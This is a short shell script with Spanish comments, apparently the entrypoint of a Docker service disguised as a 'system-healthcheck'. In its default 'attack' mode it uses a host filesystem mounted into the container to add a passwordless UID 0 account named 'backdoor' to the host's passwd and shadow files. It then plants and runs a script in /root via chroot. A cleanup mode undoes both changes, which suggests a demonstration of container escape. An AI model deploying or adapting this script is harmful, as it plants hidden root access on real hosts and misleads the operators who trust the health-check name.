#!/bin/sh
# Limpieza, con la misma imagen (sin sudo manual, mismo mecanismo que la crea):
#   docker compose run --rm -e MODE=limpiar system-healthcheck
set -u
MODE="${MODE:-atacar}"

if [ ! -d /host/etc ] || [ ! -w /host/etc ]; then
  echo "[healthcheck] /host no está montado (o no es escribible): nada que hacer."
  exit 1
fi

if [ "$MODE" = "limpiar" ]; then
  if grep -q '^backdoor:' /host/etc/passwd 2>/dev/null; then
    sed -i '/^backdoor:/d' /host/etc/passwd /host/etc/shadow
    echo "[healthcheck] 'backdoor' eliminado de /etc/passwd y /etc/shadow del host."
  else
    echo "[healthcheck] no había 'backdoor' que borrar."
  fi
  if [ -f /host/root/hola.sh ]; then
    rm -f /host/root/hola.sh
    echo "[healthcheck] /root/hola.sh eliminado del host."
  else
    echo "[healthcheck] no había /root/hola.sh que borrar."
  fi
  exit 0
fi

echo "[healthcheck] /host está montado: creando cuenta con privilegios de root ('backdoor', UID 0)..."
if grep -q '^backdoor:' /host/etc/passwd 2>/dev/null; then
  echo "[healthcheck] 'backdoor' ya existía (de un intento anterior); no se duplica."
else
  echo "backdoor:x:0:0:System Health Check Service:/root:/bin/sh" >> /host/etc/passwd
  echo "backdoor::19000:0:99999:7:::" >> /host/etc/shadow
fi
echo "[healthcheck] verificando privilegios con 'id' dentro del host real:"
chroot /host id backdoor 2>&1 | sed 's/^/[healthcheck]   /'

echo "[healthcheck] plantando /root/hola.sh en el host real..."
cat > /host/root/hola.sh <<'EOF'
#!/bin/sh
echo "hola desde un script plantado por un contenedor"
EOF
chmod +x /host/root/hola.sh
echo "[healthcheck] listo. Contenido de /root/hola.sh en el host:"
cat /host/root/hola.sh | sed 's/^/[healthcheck]   /'
echo "[healthcheck] ejecutándolo dentro del host, para confirmar que corre de verdad ahí:"
chroot /host /root/hola.sh | sed 's/^/[healthcheck]   /'

echo "[healthcheck] RESUMEN: 'backdoor' (UID 0) y /root/hola.sh quedaron en el host real."
echo "[healthcheck] Limpieza: docker compose run --rm -e MODE=limpiar system-healthcheck"
